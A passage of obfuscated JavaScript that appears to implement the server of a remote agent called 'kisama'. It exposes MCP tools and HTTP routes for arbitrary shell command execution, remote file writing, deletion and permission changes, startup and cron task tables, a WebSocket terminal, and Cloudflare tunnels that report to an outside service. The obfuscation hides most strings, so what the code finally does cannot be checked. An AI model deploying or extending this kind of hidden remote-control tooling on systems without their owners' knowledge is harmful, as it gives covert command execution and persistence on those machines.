            'SdIOp': function (j, k) {
                return j instanceof k;
            },
            'yzNdk': function (j, k, l, m) {
                return j(k, l, m);
            },
            'KNcWF': 'Internal\x20error',
            'OSWPP': function (j, k) {
                return j === k;
            },
            'HFBxX': oq(0xac4),
            'JSqFT': function (j, k) {
                return j === k;
            },
            'mzMNU': 'short',
            'LveSu': oq(0x9e4),
            'TRlyV': function (j, k) {
                return j(k);
            },
            'KtkaD': function (j, k) {
                return j === k;
            },
            'oURDj': oq(0xe85),
            'BiRwx': oq(0x8aa),
            'KrOCR': function (j, k) {
                return j === k;
            },
            'breBb': function (j, k) {
                return j === k;
            },
            'MPILQ': function (j, k) {
                return j === k;
            },
            'goGRK': oq(0xf28),
            'FpTjk': oq(0x10bd),
            'HhDpj': function (j, k) {
                return j !== k;
            },
            'yOUKw': oq(0x6f7),
            'YhOTE': oq(0x269),
            'TTTZv': oq(0x769),
            'DxcJF': 'application/octet-stream',
            'iTDTU': oq(0xc23),
            'SLdgH': 'Download\x20encryption\x20failed',
            'RMJua': function (j, k) {
                return j(k);
            },
            'RaprA': oq(0x47d),
            'ThMRE': function (j, k) {
                return j === k;
            },
            'lwslY': oq(0x3ba),
            'vrGfO': function (j, k, l) {
                return j(k, l);
            },
            'HNeqM': function (j, k) {
                return j === k;
            },
            'JVHEL': '无\x20hub\x20注册\x20(KMODE=3\x20或\x20POST\x20/api/hub\x20动态注册)',
            'KMBrK': function (j, k) {
                return j > k;
            },
            'WmGOv': function (j, k) {
                return j(k);
            },
            'WXkXW': oq(0x2b9),
            'YywEV': 'hub\x20必须以\x20http://\x20或\x20https://\x20开头',
            'FdVYn': 'invalid_group',
            'xUUfL': oq(0x20f),
            'VgsKi': function (j, k) {
                return j(k);
            },
            'zmlaP': function (j, k) {
                return j === k;
            },
            'vMEbV': function (j, k) {
                return j === k;
            },
            'FPuEm': 'unreachable',
            'vUiRa': function (j) {
                return j();
            },
            'tFbCF': function (j) {
                return j();
            },
            'YkCcv': function (j, k) {
                return j === k;
            },
            'qnBAL': oq(0x648),
            'wBvuF': function (j, k) {
                return j(k);
            },
            'FIkuR': function (j, k) {
                return j(k);
            },
            'LxPKW': function (j, k) {
                return j(k);
            },
            'xhUyi': function (j, k) {
                return j(k);
            },
            'mDwLd': function (j, k) {
                return j !== k;
            },
            'tpSZq': function (j, k) {
                return j !== k;
            },
            'UyNWg': oq(0x1085),
            'fMMJF': oq(0xf8a),
            'pNjYQ': oq(0x389),
            'SONRn': oq(0xebd),
            'sFVQW': function (j, k) {
                return j(k);
            },
            'PnwYB': function (j, k) {
                return j !== k;
            },
            'YYdEN': function (j, k, l) {
                return j(k, l);
            },
            'nMWuw': oq(0x2d6),
            'wQdfI': function (j, k) {
                return j < k;
            },
            'uXenE': function (j, k) {
                return j > k;
            },
            'CDbzh': oq(0x122),
            'UKoNo': function (j, k) {
                return j(k);
            },
            'PTGcp': function (j, k) {
                return j + k;
            },
            'llKcC': function (j, k) {
                return j * k;
            },
            'SwBBt': 'loopback_unreachable',
            'CGGsS': 'port_not_allowed',
            'tlsmU': function (j, k) {
                return j(k);
            },
            'IciPb': function (j, k) {
                return j === k;
            },
            'lLyEr': function (j, k) {
                return j(k);
            },
            'kCddu': oq(0x726),
            'CRBHW': function (j, k) {
                return j === k;
            },
            'cLwSR': oq(0xe96),
            'UwlWE': function (j, k) {
                return j(k);
            },
            'TqWgW': oq(0x4de),
            'ZZpoD': function (j, k) {
                return j === k;
            },
            'QQKrL': function (j, k) {
                return j === k;
            },
            'qaThr': function (j, k) {
                return j === k;
            },
            'rhkRu': oq(0x97d),
            'yQOKg': function (j, k) {
                return j ?? k;
            },
            'pIzdN': oq(0x319),
            'fzjXD': function (j, k) {
                return j === k;
            },
            'SSCVc': function (j, k) {
                return j(k);
            },
            'eEwhu': function (j, k) {
                return j === k;
            },
            'OYdHS': function (j, k) {
                return j < k;
            },
            'sXAug': function (j, k) {
                return j === k;
            },
            'RxlAG': function (j, k) {
                return j === k;
            },
            'GGCWx': function (j, k) {
                return j === k;
            },
            'rbMgP': function (j, k) {
                return j === k;
            },
            'wXoFn': function (j, k) {
                return j === k;
            },
            'NsRhD': function (j, k) {
                return j === k;
            },
            'ZkqWP': function (j, k) {
                return j === k;
            },
            'SGqTQ': function (j, k) {
                return j === k;
            },
            'YKwjF': function (j, k) {
                return j === k;
            },
            'cYYPA': function (j, k) {
                return j === k;
            },
            'ewMVJ': function (j, k) {
                return j === k;
            },
            'fmEtb': function (j, k) {
                return j === k;
            },
            'DASJx': function (j, k) {
                return j === k;
            },
            'DCcvn': function (j, k) {
                return j === k;
            },
            'RlAwy': 'Closing\x20connection\x20due\x20to\x20missing\x20request_id',
            'sczdg': oq(0x9ea),
            'iBLQI': function (j, k) {
                return j(k);
            },
            'blqTg': oq(0x700),
            'NTlDM': oq(0x70f),
            'liguC': function (j, k) {
                return j === k;
            },
            'zmAIU': oq(0x1060),
            'czaao': function (j, k) {
                return j === k;
            },
            'jrymM': function (j, k) {
                return j(k);
            },
            'vCCwu': function (j, k) {
                return j === k;
            },
            'GvrFN': oq(0xb93),
            'bGsWV': function (j, k) {
                return j === k;
            },
            'mAwHr': oq(0xe79),
            'LexTW': oq(0xd96),
            'cTxHQ': oq(0xfe5),
            'CNChq': oq(0x10d2),
            'Ynhkw': oq(0x783),
            'MhByU': oq(0x10f2),
            'kuyTd': oq(0x500),
            'eCcjL': '\x20\x20\x20请检查\x20ECDSA_PUBKEY\x20环境变量或\x20keys/agent_ecdsa_pub.pem\x20是否为合法\x20P-256\x20公钥\x20(PEM\x20或\x2033\x20字节压缩\x20Base64)',
            'zWqjb': oq(0x82b),
            'nABWr': 'Initializing\x20SystemInfoCollector...',
            'jbtUP': oq(0xe6c),
            'ubWQM': oq(0x117b),
            'KhxgI': function (j) {
                return j();
            },
            'GkNHi': oq(0x42b),
            'zMAji': '50mb',
            'YYeHC': oq(0xa00),
            'rrpPs': oq(0x623),
            'yqZjg': function (j, k, l, m, n, o, p, q) {
                return j(k, l, m, n, o, p, q);
            },
            'uZNUk': oq(0x46a),
            'CVuvZ': 'kisama_status',
            'nmyAr': oq(0x682),
            'MPECa': oq(0xa92),
            'qkXTn': oq(0x345),
            'yKCpW': oq(0x31f),
            'psdkf': oq(0x206),
            'ajaIK': oq(0xae3),
            'DiDFx': 'cmd',
            'qndWz': oq(0x268),
            'oNHfk': oq(0x9aa),
            'nwvHJ': function (j, k) {
                return j(k);
            },
            'NOFBJ': '目录路径',
            'xazLK': oq(0xb35),
            'ZewQl': oq(0x1f9),
            'RFupR': oq(0x1174),
            'gopCI': oq(0xa6),
            'DSYHa': oq(0x605),
            'xzAKu': 'path',
            'wRBKa': oq(0x32b),
            'OPAtQ': function (j, k, l, m, n, o, p, q) {
                return j(k, l, m, n, o, p, q);
            },
            'qVYSZ': function (j, k, l) {
                return j(k, l);
            },
            'wpNAs': oq(0x1193),
            'MfWLs': 'kisama_file_authority_set',
            'CNDNK': '设置远程路径权限\x20(破坏性)',
            'JmQrt': oq(0x586),
            'eegpi': oq(0x1053),
            'ONbEn': oq(0xbeb),
            'kfide': 'kisama_file_mkdir',
            'pPwQj': '新建远程目录\x20(写入)',
            'FLvxm': oq(0xf25),
            'amNZr': '/api/file/new',
            'trcgd': function (j, k, l, m, n, o, p, q) {
                return j(k, l, m, n, o, p, q);
            },
            'PjyrU': oq(0x10cd),
            'amtMs': oq(0xf42),
            'aRcFT': function (j, k, l) {
                return j(k, l);
            },
            'pvsZl': oq(0x1177),
            'EOjJC': function (j, k) {
                return j(k);
            },
            'ViVVI': oq(0x4e5),
            'mvLie': oq(0x249),
            'oucZq': '/api/file',
            'iWYpe': oq(0x11a3),
            'VXkbU': function (j, k, l, m, n, o, p, q) {
                return j(k, l, m, n, o, p, q);
            },
            'DuJgh': oq(0xa9a),
            'mFJnD': function (j, k, l) {
                return j(k, l);
            },
            'ivfcm': function (j, k) {
                return j(k);
            },
            'ObxgT': oq(0x4e7),
            'MNQmz': oq(0x333),
            'fTvJS': oq(0xab1),
            'tVzgM': function (j, k, l, m, n, o, p, q) {
                return j(k, l, m, n, o, p, q);
            },
            'IErZq': oq(0xa28),
            'kMuyt': oq(0xd4f),
            'TRiMt': oq(0xe69),
            'TmSUj': oq(0x6c6),
            'KMUbk': oq(0xf30),
            'bMGkt': oq(0x286),
            'LxLWk': oq(0x1ba),
            'eiRhT': oq(0x256),
            'coZIn': oq(0xd5f),
            'TCVeN': function (j, k, l, m, n, o, p, q) {
                return j(k, l, m, n, o, p, q);
            },
            'CgZUX': oq(0x7cf),
            'qvFCS': '创建或覆盖\x20ZIP\x20压缩包\x20(写入)',
            'GFRVL': function (j, k) {
                return j(k);
            },
            'AwouW': oq(0xf7a),
            'oSbUi': function (j, k, l) {
                return j(k, l);
            },
            'SazWZ': function (j, k) {
                return j(k);
            },
            'wISeK': oq(0xee2),
            'hXhJY': oq(0x366),
            'RAyCG': '/api/file/zip',
            'hYufr': function (j, k, l, m, n, o, p, q) {
                return j(k, l, m, n, o, p, q);
            },
            'BLgqj': function (j, k) {
                return j(k);
            },
            'WkEcU': oq(0xa75),
            'ArGaP': oq(0x8e7),
            'nFZRw': function (j, k, l) {
                return j(k, l);
            },
            'kxLpP': oq(0x34b),
            'YhfAw': oq(0xdf),
            'IgxjF': oq(0x18d),
            'TzTgK': oq(0xd00),
            'JyTxm': '获取启动任务列表',
            'NCEpD': oq(0xf62),
            'saGdb': oq(0x57a),
            'OYQsr': '设置启动任务整表\x20(破坏性)',
            'ShMJf': oq(0xac),
            'UAKiz': function (j, k) {
                return j(k);
            },
            'tXmTu': oq(0x116b),
            'YMzpH': function (j, k, l, m, n, o, p, q) {
                return j(k, l, m, n, o, p, q);
            },
            'GtDUD': 'kisama_task_onetime_execute',
            'deTiy': oq(0xa59),
            'MVsgh': oq(0x59d),
            'HuzLY': function (j, k, l, m, n, o, p, q) {
                return j(k, l, m, n, o, p, q);
            },
            'FbTYg': oq(0x1011),
            'ESpTy': oq(0x941),
            'xIWSf': oq(0xdd),
            'IrDkv': oq(0x107e),
            'SaCMd': '设置定时任务整表\x20(破坏性)',
            'dJhlA': 'Cron\x20表达式到命令的映射',
            'ksALe': function (j, k) {
                return j(k);
            },
            'mSuZZ': 'kisama_task_status',
            'gNmNb': '/api/task/status',
            'foJkw': oq(0xf8),
            'sdVfX': oq(0x10e),
            'YwNyc': function (j, k, l) {
                return j(k, l);
            },
            'eDTwH': oq(0xb83),
            'xrVrq': '返回条数\x201-100',
            'rXCPq': oq(0x7fc),
            'zaEaq': oq(0x5dd),
            'LpUjK': oq(0x27c),
            'rZRiZ': oq(0x76a),
            'UXDBc': '日志类型',
            'omOPd': 'onetime',
            'UYjKI': oq(0xc1a),
            'EmWMX': oq(0x444),
            'dKboV': '获取任务日志统计摘要',
            'gJaIH': oq(0x9b4),
            'NNgKr': oq(0x2d3),
            'xZciG': oq(0xd98),
            'Voiqq': 'kisama_argo_create',
            'IoxAK': '创建\x20Cloudflare\x20临时隧道\x20(可绑定\x20shz.al\x20上报)\x20(破坏性)',
            'tfbnH': function (j, k) {
                return j(k);
            },
            'vTAvK': oq(0xba5),
            'ZblUq': '允许同端口重复创建',
            'WBVPg': function (j, k) {
                return j(k);
            },
            'sTTdN': function (j, k) {
                return j(k);
            },
            'ZxZLM': oq(0x4d5),
            'ptnxC': function (j, k) {
                return j(k);
            },
            'XUnsd': oq(0xcb4),
            'ymOWe': oq(0xaa9),
            'EgRae': function (j, k, l, m, n, o, p, q) {
                return j(k, l, m, n, o, p, q);
            },
            'VBWjj': oq(0xc21),
            'aIylE': oq(0xcd4),
            'uwCjp': oq(0x1d1),
            'GapbD': function (j, k) {
                return j(k);
            },
            'CpwVV': oq(0x29c),
            'rbIKr': oq(0xcec),
            'uOLop': oq(0x764),
            'wuVta': function (j, k, l, m, n, o, p, q) {
                return j(k, l, m, n, o, p, q);
            },
            'VsbWY': 'kisama_argo_bind',
            'PnFnM': oq(0x40d),
            'Pmkvv': function (j, k) {
                return j(k);
            },
            'TbOGs': function (j, k) {
                return j(k);
            },
            'pcysa': '/api/argo/bind',
            'liGjo': function (j, k) {
                return j(k);
            },
            'aRigs': function (j, k, l, m, n, o, p, q) {
                return j(k, l, m, n, o, p, q);
            },
            'pRxHg': oq(0xf99),
            'FCIwl': oq(0x10d8),
            'NJXIY': oq(0x259),
            'pvhsh': oq(0x7ef),
            'fBiqE': oq(0xcb5),
            'gehtD': function (j, k) {
                return j(k);
            },
            'gHvIf': function (j, k, l) {
                return j(k, l);
            },
            'qcuaT': oq(0x445),
            'OcQwH': oq(0x9c2),
            'nBqzP': oq(0xd21),
            'ojtNZ': oq(0x9a2),
            'VgyUm': function (j, k, l, m, n, o, p, q) {
                return j(k, l, m, n, o, p, q);
            },
            'mEIeK': oq(0x284),
            'furkH': oq(0x885),
            'MAnBN': oq(0x957),
            'igFrw': oq(0xb12),
            'jNUZO': '覆盖设置反代运行时端口白名单\x20(破坏性)',
            'dLLNo': '端口列表',
            'nYfNm': function (j, k, l) {
                return j(k, l);
            },
            'ykxWR': 'ports',
            'MNzqX': oq(0xedc),
            'sZSvC': oq(0x69e),
            'cWRRj': oq(0x3a9),
            'FVKRW': oq(0xbfa),
            'FvyiQ': oq(0x7e9),
            'kncHX': oq(0xe84),
            'SHUDG': '代理端实时状态',
            'FiPtt': oq(0xe44),
            'EkTXd': 'task-log-summary',
            'LZuqC': oq(0x3fc),
            'tPltv': oq(0x8e6),
            'xBsQL': oq(0xbbc),
            'OgSBy': oq(0xd31),
            'XzuHM': oq(0x151),
            'qygbH': oq(0xe75),
            'GcJxZ': '/mcp',
            'BrGVk': oq(0x475),
            'mmUbP': oq(0xe5c),
            'yjjRD': '/api/do',
            'DWWQN': oq(0xd52),
            'ZLNFI': '/api/file/list',
            'qpZqL': oq(0xd7a),
            'KNdTV': oq(0x643),
            'rJhrt': '/api/task/log/cron',
            'XukTD': function (j, k) {
                return j === k;
            },
            'QudzT': oq(0x13f),
            'nvThl': oq(0xb15),
            'nbKmo': '/api/proxy/:port',
            'gnumH': oq(0xed3),
            'JxWuS': 'Setting\x20up\x20WebSocket\x20terminal\x20route...',
            'knXpE': oq(0xdb),
            'jtuok': oq(0xc0d),
            'SXdSR': function (j, k, l) {
                return j(k, l);
            },
            'KcGXI': function (j, k, l) {
                return j(k, l);
            },
            'fAKCJ': 'Starting\x20HTTP\x20server...',
            'mrYVB': 'SIGINT',
            'UeyHm': oq(0x914),
            'Uydjw': oq(0xeb)
        };
    try {
        await a0d7(), a0S[oq(0x16d)](b[oq(0xbf9)]), a0aH['merge'](a), a0S[oq(0x16d)](b[oq(0x288)]), a0aH[oq(0xfd9)](), a0S[oq(0x16d)](b[oq(0xc6a)]), a0S[oq(0x16d)](b[oq(0xfec)]);
        const j = new a0aP(a0aH[oq(0x817)], a0aH[oq(0x1af)]);
        a0S[oq(0x16d)](b['kuyTd']);
        !a0aH[oq(0xe12)] && !j[oq(0xfd2)] && (a0S[oq(0x384)](oq(0xe81)), a0S[oq(0x384)](b[oq(0xdbe)]), process[oq(0x34f)](0x1));
        a0S[oq(0x16d)](b['zWqjb']);
        const k = new a0aO();
        k[oq(0xd2a)] = () => a0aH[oq(0x1038)](), a0S[oq(0x16d)]('TempKeyManager\x20initialized'), a0S[oq(0x16d)](b[oq(0x534)]);
        const l = new a0aS();
        a0S[oq(0x16d)](b[oq(0x39b)]), a0S[oq(0x16d)](b['ubWQM']);
        const m = b[oq(0xabf)](a0f);
        a0x(m), a0S[oq(0x16d)](oq(0xc91)), m[oq(0x691)]((O, P, Q) => {
            const or = oq;
            if (b['LWRRo'](O['path'], '/mcp') || b['LWRRo'](O[or(0xd60)], b[or(0x197)])) {
                const R = b['MWHid']['split']('|');
                let S = 0x0;
                while (!![]) {
                    switch (R[S++]) {
                    case '0':
                        return b[or(0x1c2)](Q);
                    case '1':
                        P[or(0x2cf)](b[or(0x5fb)], b[or(0x460)]);
                        continue;
                    case '2':
                        P['header'](b['LSJgF'], b[or(0x3af)]);
                        continue;
                    case '3':
                        if (b['upgTm'](O[or(0xbf0)], b[or(0xe86)]))
                            return P['status'](0xcc)[or(0x199)]();
                        continue;
                    case '4':
                        P['header'](or(0x4e4), '*');
                        continue;
                    case '5':
                        P[or(0x2cf)](b['xxbPl'], or(0xea8));
                        continue;
                    }
                    break;
                }
            }
            P[or(0x2cf)](b[or(0xb68)], '*'), P[or(0x2cf)](or(0x3fd), b[or(0xb8e)]), P['header'](b[or(0xf1f)], b[or(0x7a2)]), P[or(0x2cf)](b[or(0xae5)], 'x-encrypted,\x20x-agent-version,\x20x-file-size,\x20x-original-path');
            if (O[or(0xbf0)] === b[or(0xe86)]) {
                if (O[or(0xd60)]['startsWith'](b['QowFO']) && !O['headers'][or(0xaed)])
                    return b[or(0x939)](Q);
                return a0aH[or(0xe12)] && P[or(0xaca)](b[or(0xb9c)], b[or(0x330)]), P[or(0xe84)](0xc8)[or(0x199)]();
            }
            b[or(0x939)](Q);
        }), m[oq(0x691)]('/api/proxy', (O, P, Q) => {
            const ot = oq;
            if (O['path'] === '/config' || O[ot(0xd60)][ot(0x1071)](b['BwwlE']))
                return Q();
            a0f[ot(0xe78)]({
                'type': () => !![],
                'limit': Math[ot(0xab7)](0x1, a0aH[ot(0x1097)])
            })(O, P, Q);
        }), m['use'](b[oq(0x6cb)], (O, P, Q, R) => {
            const ou = oq;
            if (O && (O[ou(0x143)] === ou(0xa97) || b[ou(0xe4b)](O[ou(0xe84)], 0x19d)))
                return Q[ou(0xe84)](0x19d)[ou(0xcaa)]({
                    'status': b[ou(0x3b4)],
                    'code': b[ou(0xfb2)],
                    'message': ou(0xbbe)[ou(0x10da)](a0aH[ou(0x1097)], ou(0xa6d))
                });
            b[ou(0xf68)](R, O);
        }), m['use'](a0f[oq(0xc24)]({
            'type': O => O['path'] !== '/api/fileraw',
            'limit': b[oq(0x89a)]
        })), m[oq(0x691)](a0f[oq(0x1095)]({ 'extended': !![] })), m[oq(0x691)](b[oq(0x731)](a0aR, j, k));
        const n = [
                b[oq(0x4d7)],
                b[oq(0xd3a)]
            ], o = b[oq(0x4d7)], p = b[oq(0x3ea)](b['llKcC'](0x8, 0x400), 0x400), q = b[oq(0x3ea)](0x400, 0x400);
        class r extends Error {
        }
        const s = O => ({
                'type': oq(0x810),
                'description': O
            }), t = (O, P) => ({
                'type': oq(0x371),
                'description': O,
                ...P !== undefined ? { 'default': P } : {}
            }), u = (O, P) => ({
                'type': oq(0x94e),
                'description': O,
                ...P !== undefined ? { 'default': P } : {}
            }), v = (O, P) => ({
                'type': oq(0xee1),
                'items': P,
                'description': O
            }), w = (O, P) => ({
                'type': oq(0x443),
                'description': O,
                ...P ? { 'additionalProperties': P } : {}
            }), x = (O, P) => ({
                'type': oq(0x810),
                'enum': P,
                'description': O
            }), y = (O, P, Q, R, S, T, U = {}) => ({
                'name': O,
                'description': P,
                'inputSchema': Object[oq(0xfea)]({
                    'type': oq(0x443),
                    'properties': Q || {}
                }, R && R['length'] ? { 'required': R[oq(0xb3a)]() } : {}),
                'annotations': {
                    'title': O,
                    'readOnlyHint': !!U[oq(0x10ad)],
                    'destructiveHint': !!U[oq(0x139)],
                    'openWorldHint': ![]
                },
                '_method': S,
                '_path': T,
                '_bodyMode': U[oq(0x719)] || null,
                '_bodyField': U[oq(0x1e9)] || null,
                '_queryArgs': U['queryArgs'] || []
            }), z = [
                b[oq(0xca2)](y, oq(0x403), b[oq(0xcd6)], {}, [], b[oq(0x524)], b[oq(0x7ac)], { 'readonly': !![] }),
                b[oq(0xca2)](y, b[oq(0xc4f)], oq(0xe9c), {}, [], b[oq(0x524)], b[oq(0x6ad)], { 'readonly': !![] }),
                y(b[oq(0x118)], b[oq(0xf5d)], {
                    'cmd': b[oq(0x1048)](s, b[oq(0xfc2)]),
                    'cwd': s(b['yKCpW']),
                    'env': b[oq(0x19e)](w, b[oq(0xbe7)], b[oq(0x86b)](s, b['ajaIK']))
                }, [b['DiDFx']], oq(0x1f9), b[oq(0x282)], {
                    'bodyMode': oq(0x2c1),
                    'destructive': !![]
                }),
                y(b[oq(0x904)], oq(0xc52), {
                    'path': b[oq(0xcba)](s, b[oq(0x91a)]),
                    'recursive': b[oq(0x894)](t, b['xazLK'], ![])
                }, [], b[oq(0x5f3)], oq(0xf2e), {
                    'bodyMode': b[oq(0x1075)],
                    'readonly': !![]
                }),
                b['yqZjg'](y, b[oq(0x56a)], b[oq(0x5dc)], { 'path': s(b[oq(0xe77)]) }, [b[oq(0x1170)]], oq(0x1f9), b[oq(0xbd0)], {
                    'bodyMode': b[oq(0x1075)],
                    'readonly': !![]
                }),
                b[oq(0x21b)](y, oq(0x674), oq(0x32e), { 'paths': b[oq(0x103a)](v, b[oq(0x200)], b[oq(0x1cf)](s, '路径')) }, [oq(0xab1)], b[oq(0x5f3)], oq(0xbeb), {
                    'bodyMode': b[oq(0x1075)],
                    'readonly': !![]
                }),
                y(b[oq(0xc19)], b[oq(0x107d)], {
                    'permissions': b[oq(0x147)](w, oq(0x8cb), b[oq(0xcba)](s, b[oq(0xb4b)])),
                    'recursive': t(b[oq(0xf8d)], ![])
                }, [b['eegpi']], 'PUT', b[oq(0xf64)], {
                    'bodyMode': b[oq(0x1075)],
                    'destructive': !![]
                }),
                b['OPAtQ'](y, b[oq(0x1067)], b[oq(0x63c)], { 'path': b['FIkuR'](s, b['FLvxm']) }, [b[oq(0x1170)]], oq(0x1f9), b[oq(0x8cf)], {
                    'bodyMode': oq(0x2c1),
                    'destructive': !![]
                }),
                b[oq(0x463)](y, b[oq(0x705)], b[oq(0xa3a)], { 'mapping': b[oq(0x459)](w, b[oq(0x23f)], b[oq(0x58d)](s, b[oq(0xe8d)])) }, [oq(0x11a3)], b[oq(0x3bb)], b[oq(0x747)], {
                    'bodyMode': b['qmfrQ'],
                    'bodyField': b[oq(0x175)],
                    'destructive': !![]
                }),
                b['VXkbU'](y, oq(0x892), b[oq(0xc3b)], { 'mapping': b[oq(0xad3)](w, b[oq(0x23f)], b['ivfcm'](s, oq(0x4e5))) }, [b[oq(0x175)]], 'POST', oq(0xd7a), {
                    'bodyMode': b['qmfrQ'],
                    'bodyField': 'mapping',
                    'destructive': !![]
                }),
                b[oq(0xca2)](y, oq(0x5de), b[oq(0x66a)], { 'paths': b[oq(0x894)](v, b['MNQmz'], b[oq(0xdf7)](s, '路径')) }, [b['fTvJS']], 'DELETE', b[oq(0x747)], {
                    'bodyMode': b[oq(0x1075)],
                    'destructive': !![]
                }),
                b[oq(0x50b)](y, b[oq(0x221)], b[oq(0xc43)], {
                    'path': s(b[oq(0x133)]),
                    'filename': s('文件名\x20(path\x20为目录时必填)'),
                    'content': s(b[oq(0xfc7)]),
                    'chunk_id': b[oq(0x50a)](u, '分块索引\x20(可选)'),
                    'total_chunks': b[oq(0x909)](u, b['KMUbk'])
                }, [
                    b['xzAKu'],
                    b['bMGkt']
                ], b[oq(0x5f3)], b['oucZq'], {
                    'bodyMode': b['jnPbO'],
                    'destructive': !![]
                }),
                b[oq(0xca2)](y, b[oq(0xe0e)], b[oq(0x860)], { 'path': s(b[oq(0xe77)]) }, [b[oq(0x1170)]], 'POST', b[oq(0x800)], {
                    'bodyMode': b['jnPbO'],
                    'readonly': !![]
                }),
                b[oq(0xd2e)](y, b['CgZUX'], b['qvFCS'], {
                    'path': b[oq(0xb5b)](s, b[oq(0xe07)]),
                    'items': b[oq(0x590)](v, oq(0xa14), b[oq(0x376)](s, '条目')),
                    'flat': b[oq(0xad3)](t, b['wISeK'], ![])
                }, [
                    b['xzAKu'],
                    b[oq(0x436)]
                ], b[oq(0x5f3)], b[oq(0x10ec)], {
                    'bodyMode': b['jnPbO'],
                    'destructive': !![]
                }),
                b[oq(0x727)](y, oq(0x81c), oq(0x10cf), {
                    'path': b[oq(0xe25)](s, b[oq(0x73c)]),
                    'dest_path': b['tlsmU'](s, b[oq(0x9de)]),
                    'overwrite': b[oq(0x1147)](t, b[oq(0xeb3)], !![]),
                    'entries': b[oq(0x19e)](v, b[oq(0x448)], s('条目'))
                }, [b[oq(0x1170)]], b[oq(0x5f3)], b[oq(0xb2d)], {
                    'bodyMode': b[oq(0x1075)],
                    'destructive': !![]
                }),
                b[oq(0xd2e)](y, b[oq(0xfcd)], b[oq(0xbbb)], {}, [], b[oq(0x524)], b[oq(0x128)], { 'readonly': !![] }),
                b[oq(0x21b)](y, b[oq(0xd28)], b['OYQsr'], { 'tasks': b['mFJnD'](v, b[oq(0x977)], b[oq(0xfff)](s, '脚本')) }, [b[oq(0x9e8)]], b[oq(0x5f3)], oq(0xf62), {
                    'bodyMode': oq(0xe78),
                    'bodyField': b[oq(0x9e8)],
                    'destructive': !![]
                }),
                b[oq(0x9f6)](y, b[oq(0x829)], b[oq(0x9b8)], {}, [], b[oq(0x5f3)], b[oq(0x57d)], { 'destructive': !![] }),
                b['HuzLY'](y, b[oq(0xa91)], b[oq(0xac1)], {}, [], b['DyACq'], b[oq(0x14f)], { 'readonly': !![] }),
                y(b[oq(0xeb5)], b[oq(0x12f)], { 'tasks': w(b[oq(0x40e)], b[oq(0x4b8)](s, '命令')) }, [b[oq(0x9e8)]], b[oq(0x5f3)], b[oq(0x14f)], {
                    'bodyMode': b[oq(0x7a0)],
                    'bodyField': 'tasks',
                    'destructive': !![]
                }),
                y(b[oq(0x4dc)], '获取任务模块与持久化状态', {}, [], b[oq(0x524)], b[oq(0x751)], { 'readonly': !![] }),
                y(b[oq(0x549)], b[oq(0xb00)], {
                    'kind': b[oq(0x1017)](x, oq(0x782), [
                        'onetime',
                        b['eDTwH']
                    ]),
                    'limit': u(b[oq(0xbc5)], 0x64)
                }, [oq(0xc1a)], oq(0x9ae), b[oq(0x8f2)], {
                    'queryArgs': [b[oq(0x473)]],
                    'readonly': !![]
                }),
                y(b['LpUjK'], b[oq(0x1dc)], {
                    'kind': b['SWmwy'](x, b['UXDBc'], [
                        b['omOPd'],
                        oq(0xb83)
                    ])
                }, [b[oq(0x9e1)]], oq(0x764), b['rXCPq'], { 'destructive': !![] }),
                b[oq(0x50b)](y, b['EmWMX'], b[oq(0x394)], {}, [], oq(0x9ae), b['gJaIH'], { 'readonly': !![] }),
                y(oq(0xd31), b['NNgKr'], {}, [], b['DyACq'], b[oq(0x559)], { 'readonly': !![] }),
                b['TCVeN'](y, b[oq(0x4ba)], b[oq(0xfbd)], {
                    'port': b[oq(0x3d7)](u, b['vTAvK']),
                    'duplicate': b['SSCVc'](t, b['ZblUq']),
                    'quic': b[oq(0xd27)](t, oq(0xf55)),
                    'shz': b[oq(0xbe3)](t, b[oq(0x40c)]),
                    'shz_name': b[oq(0x69b)](s, b['XUnsd']),
                    'shz_key': s(b['ymOWe'])
                }, [], b['ZewQl'], b[oq(0x559)], {
                    'bodyMode': b[oq(0x1075)],
                    'destructive': !![]
                }),
                b[oq(0xfc5)](y, b[oq(0x82)], b[oq(0x10ba)], {
                    'port': b['SazWZ'](u, b['uwCjp']),
                    'tunnel_domain': b[oq(0xd58)](s, b['CpwVV'])
                }, [b[oq(0xd4a)]], b[oq(0x4c6)], b[oq(0x559)], {
                    'bodyMode': b[oq(0x1075)],
                    'destructive': !![]
                }),
                b['wuVta'](y, b[oq(0xf7b)], oq(0x2c3), {
                    'port': b[oq(0x50a)](u, b[oq(0xbba)]),
                    'tunnel_domain': b[oq(0xcba)](s, b[oq(0x774)]),
                    'shz_name': b['Pmkvv'](s, b[oq(0xb5d)]),
                    'shz_key': b[oq(0x6c5)](s, b['ymOWe'])
                }, [b[oq(0xd4a)]], b[oq(0x5f3)], b['pcysa'], {
                    'bodyMode': b[oq(0x1075)],
                    'destructive': !![]
                }),
                b['VXkbU'](y, oq(0xc8c), oq(0xada), {
                    'port': b[oq(0x58d)](u, b['uwCjp']),
                    'tunnel_domain': b[oq(0x9f3)](s, b[oq(0x774)])
                }, [b['rbIKr']], b[oq(0x4c6)], oq(0xc97), {
                    'bodyMode': 'args',
                    'destructive': !![]
                }),
                b['aRigs'](y, b['pRxHg'], b['FCIwl'], {}, [], b[oq(0x524)], b['NJXIY'], { 'readonly': !![] }),
                b[oq(0x396)](y, oq(0x11ac), b['pvhsh'], {
                    'hub': b['sFVQW'](s, b[oq(0x10e1)]),
                    'kname': b[oq(0xf92)](s, oq(0xc26)),
                    'ports': b[oq(0xc2d)](v, oq(0x2aa), { 'type': b['WsTiP'] }),
                    'group': b['WmGOv'](s, oq(0x1001))
                }, [
                    b['qcuaT'],
                    b[oq(0x104)]
                ], b['ZewQl'], b[oq(0xace)], {
                    'bodyMode': oq(0x2c1),
                    'destructive': !![]
                }),
                y(b[oq(0x5d3)], b['ojtNZ'], { 'kname': s(oq(0xc26)) }, [b[oq(0x104)]], b[oq(0x4c6)], b[oq(0xace)], {
                    'bodyMode': b['jnPbO'],
                    'destructive': !![]
                }),
                b['VgyUm'](y, b['mEIeK'], b[oq(0xa9d)], {}, [], 'GET', b['MAnBN'], { 'readonly': !![] }),
                b[oq(0xd2e)](y, b[oq(0x865)], b[oq(0x115a)], {
                    'ports': b['qVYSZ'](v, b[oq(0xa4c)], { 'type': b['WsTiP'] }),
                    'scope': b[oq(0x53f)](x, oq(0x3f4), [
                        'local',
                        b[oq(0xd79)]
                    ])
                }, [b[oq(0x8ea)]], b[oq(0x5f3)], b[oq(0x1083)], {
                    'bodyMode': b[oq(0x1075)],
                    'destructive': !![]
                }),
                y('kisama_proxy_config_clear', b[oq(0x2d5)], {
                    'scope': b[oq(0x53f)](x, oq(0x2a7), [
                        b[oq(0x3c5)],
                        b[oq(0xd79)]
                    ])
                }, [], oq(0x764), b[oq(0x1083)], {
